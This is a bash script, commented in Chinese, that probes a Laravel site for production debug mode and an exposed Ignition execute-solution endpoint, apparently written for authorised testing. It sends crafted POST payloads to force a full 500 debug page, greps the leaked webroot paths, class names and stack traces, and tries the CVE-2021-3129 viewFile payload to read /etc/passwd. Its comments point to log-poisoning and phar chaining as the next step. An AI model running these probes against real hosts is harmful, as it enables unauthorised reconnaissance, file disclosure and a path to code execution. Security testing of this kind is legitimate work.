#!/usr/bin/env bash
# =============================================================================
# Laravel 生产 debug 开启 + Ignition execute-solution 未鉴权
#   → 500 完整调试页泄露 webroot 绝对路径 / 类名 / 调用栈
#
# 零凭据 · 只读 · 单目标
# 用法:
#   bash ign_debug_500_leak_probe.sh <HOST>              # 正常 DNS
#   bash ign_debug_500_leak_probe.sh <HOST> <RESOLVE_IP> # 强制回源 IP（带 SNI）
#
# 环境要求: curl >= 7.64（需 --noproxy）
# 铁律: 必须 --noproxy '*' 直连；平台 mitm 代理会改写响应造成假阴性。
#       串行执行，每步间隔 2s，全部只读。
# =============================================================================
set -u
HOST="${1:?usage: $0 <HOST> [RESOLVE_IP]}"
RES="${2:-}"
OUT="${OUT:-./ign_out}"
mkdir -p "$OUT"

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -sS -k -4 --noproxy '*' --max-time 30 -A "$UA")
[ -n "$RES" ] && C+=(--resolve "$HOST:443:$RES")
B="https://$HOST"

echo "=== [1] 组件在线 + 自报命令能力"
# 判据: 200 / 29B / {"can_execute_commands":true}
"${C[@]}" "$B/_ignition/health-check" -D "$OUT/health.hdr" -o "$OUT/health.body" \
  -w '[%{http_code} %{size_download}B]\n'
cat "$OUT/health.body"; echo
sleep 2

echo
echo "=== [2] execute-solution 路由真实注册"
# 判据: 405 + allow: POST + "The GET method is not supported for this route. Supported methods: POST."
"${C[@]}" -D "$OUT/es_get.hdr" -o "$OUT/es_get.body" \
  -w '[%{http_code} %{size_download}B]\n' "$B/_ignition/execute-solution"
grep -iE '^(HTTP/|allow:|content-type:)' "$OUT/es_get.hdr"
head -c 400 "$OUT/es_get.body"; echo
sleep 2

echo
echo "=== [2b] 阴性对照: 同前缀随机路径（排除前缀泛兜底）"
# 判据: 404（nginx 原生页）。若同为 405 ⇒ 405 无判据价值，本条不成立。
"${C[@]}" -o "$OUT/es_neg.body" -w '[%{http_code} %{size_download}B]\n' \
  "$B/_ignition/zzzrandom123"
sleep 2

echo
echo "=== [3] 主判据: 缺参触发完整 500 调试页"
# 判据: HTTP 500 + 数十万字节 + body 含 webroot 绝对路径 / 类名 / 调用栈
"${C[@]}" -D "$OUT/ign500.hdr" -o "$OUT/ign500.html" \
  -w '[%{http_code} %{size_download}B]\n' \
  -X POST "$B/_ignition/execute-solution" \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  --data-binary '{"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution","parameters":{}}'

echo "--- 泄露的绝对路径（去重前 50 条）:"
grep -oE '/(www|var|home|opt|srv|usr)[^ "<]*' "$OUT/ign500.html" 2>/dev/null | sort -u | head -50
echo "--- 泄露的异常/类名（去重前 20 条）:"
grep -oE '[A-Za-z0-9_\\]+(Exception|Solution|ServiceProvider)' "$OUT/ign500.html" 2>/dev/null | sort -u | head -20
echo "--- 首行:"
head -c 300 "$OUT/ign500.html"; echo
sleep 2

echo
echo "=== [3b] 对照: 省略 solution 字段（证明 500 分支走真实解析路径）"
# 判据: 302 Location: https://<HOST> （控制器前置校验生效），不是静态错误页
"${C[@]}" -D "$OUT/ign_nosol.hdr" -o /dev/null \
  -w '[%{http_code} %{size_download}B]\n' \
  -X POST "$B/_ignition/execute-solution" \
  -H 'Content-Type: application/json' --data-binary '{"parameters":{}}'
grep -iE '^(HTTP/|location:)' "$OUT/ign_nosol.hdr"
sleep 2

echo
echo "=== [4] 边界: CVE-2021-3129 是否真能读文件"
# 判据（本类目标常见结果）: 200 + Content-Length: 0 + 空 body
#   ⇒ MakeViewVariableOptionalSolution 的 token_get_all 比对失败后 return false，
#     file_get_contents / file_put_contents 未执行，链未打通 ⇒ 只报信息泄露。
# 若返回非空文件内容 ⇒ 可继续 CVE-2021-3129 日志投毒/phar 链（需 RoE 覆盖写操作）。
"${C[@]}" -D "$OUT/read.hdr" -o "$OUT/read.body" \
  -w '[%{http_code} %{size_download}B]\n' \
  -X POST "$B/_ignition/execute-solution" \
  -H 'Content-Type: application/json' \
  --data-binary '{"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution","parameters":{"viewFile":"/etc/passwd","variableName":"doesnotexist"}}'
grep -iE '^(HTTP/|content-length:)' "$OUT/read.hdr"
echo "body 字节数: $(wc -c < "$OUT/read.body")"

# =============================================================================
# 判读表
#   200 + {"can_execute_commands":true}      ⇒ Ignition 在线
#   405 + allow: POST + Laravel 文案         ⇒ execute-solution 路由真实注册
#   同前缀随机 404                            ⇒ 排除前缀兜底
#   500 + >100KB + webroot/vendor 绝对路径    ⇒ 调试模式泄露成立（主结论）
#   302/419/422                               ⇒ 前置校验在位，正常
#   403 全站（含静态资源）                     ⇒ 出口 IP 被边缘封禁，换节点，勿判阴性
#   000 / TLS EOF                             ⇒ 代理/TLS 问题，先 --noproxy '*' 重放
#   步骤 4 恒 200+0B                          ⇒ CVE-2021-3129 未打通，只报 info-expose
# =============================================================================